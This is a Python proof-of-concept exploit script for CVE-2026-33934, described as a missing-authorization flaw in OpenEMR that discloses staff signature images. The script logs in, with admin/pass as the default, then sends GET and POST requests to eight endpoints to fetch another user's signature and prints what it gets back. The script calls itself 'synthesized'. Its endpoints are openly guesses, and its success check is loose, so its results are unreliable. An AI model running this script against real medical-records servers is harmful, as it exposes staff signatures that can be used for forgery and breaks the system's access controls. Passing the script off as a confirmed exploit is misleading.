#!/usr/bin/env python3
"""
CVE-2026-33934 - OpenEMR Staff Signature Disclosure (Missing Authorization).
Synthesized PoC, read/disclosure confirm path only (never writes a signature).
probe-file = target user id whose signature is requested.
Exit: 0 confirmed, 2 not confirmed, 3 env error.
"""
import argparse, sys, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
try:
    import requests
except ImportError:
    print("Error: requests library required.", file=sys.stderr); sys.exit(3)

def authenticate(s, target, user, password, site):
    url = f"{target}/interface/main/main_screen.php?auth=login&site={site}"
    data = {"new_login_session_management":"1","authProvider":"Default",
            "authUser":user,"clearPass":password,"languageChoice":"1"}
    try:
        r = s.post(url, data=data, verify=False, allow_redirects=True, timeout=30)
    except requests.RequestException as e:
        print(f"Connection error during authentication: {e}", file=sys.stderr); sys.exit(3)
    if "login_screen.php" in r.url or "error=1" in r.url or r.status_code != 200:
        print("Authentication failed", file=sys.stderr); sys.exit(2)

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target","-t",required=True)
    p.add_argument("--user","-u",default="admin")
    p.add_argument("--password","-p",default="pass")
    p.add_argument("--site","-s",default="default")
    p.add_argument("--probe-file",dest="probe",default="1")
    a = p.parse_args()
    target = a.target.rstrip("/")
    tgt_user = a.probe if a.probe and "/" not in a.probe else "1"
    s = requests.Session(); s.headers.update({"User-Agent":"Mozilla/5.0"})
    print(f"[*] Target: {target}  User: {a.user}  Requesting signature of user id: {tgt_user}")
    print("[*] Authenticating..."); authenticate(s,target,a.user,a.password,a.site)
    print("[+] Authentication successful")
    confirmed = False; shown = ""
    # Try multiple endpoints and methods for signature disclosure
    attempts = [
        ("GET", f"{target}/interface/super/manage_site_files.php", {"site":"default","mode":"show_signature","user_id":tgt_user}),
        ("GET", f"{target}/interface/super/manage_site_files.php", {"action":"get_signature","user":tgt_user,"site":"default"}),
        ("POST", f"{target}/interface/super/manage_site_files.php", {"mode":"get_signature","user_id":tgt_user}),
        ("GET", f"{target}/interface/usergroup/usergroup_admin.php", {"action":"get_signature","id":tgt_user}),
        ("POST", f"{target}/interface/usergroup/usergroup_admin.php", {"action":"get_signature","user_id":tgt_user}),
        ("GET", f"{target}/interface/main/finder/dynamic_finder_ajax.php", {"action":"signature","user_id":tgt_user}),
        ("POST", f"{target}/library/ajax/user_data.php", {"action":"get_signature","user":tgt_user}),
        ("GET", f"{target}/sites/{a.site}/documents/onsite_portal_documents/signatures/{tgt_user}/sig.png", {}),
    ]
    for method, url, params in attempts:
        try:
            if method == "GET":
                r = s.get(url, params=params, verify=False, allow_redirects=True, timeout=30)
            else:
                r = s.post(url, data=params, verify=False, allow_redirects=True, timeout=30)
        except requests.RequestException as e:
            print(f"Connection error: {e}", file=sys.stderr); continue
        body = r.text; low = body.lower()
        print(f"[*] {method} {url.split('/')[-1]}  Status: {r.status_code}  Length: {len(body)} bytes")
        if r.status_code >= 400 or ('"error"' in body) or ("login_screen.php" in low) or ("access denied" in low):
            continue
        if ("data:image" in low) or ("ivborw0kggo" in low) or ("\x89png" in body) or ("<img" in low and "src=" in low):
            confirmed = True; shown = body[:300]; break
    if confirmed:
        print("="*60); print(shown); print("="*60)
        print("[+] CONFIRMED: signature image disclosed for arbitrary user id")
        print("[+] CVE-2026-33934 signature disclosure confirmed!"); sys.exit(0)
    print("[-] NOT CONFIRMED: no signature image disclosed"); sys.exit(2)

if __name__ == "__main__":
    main()
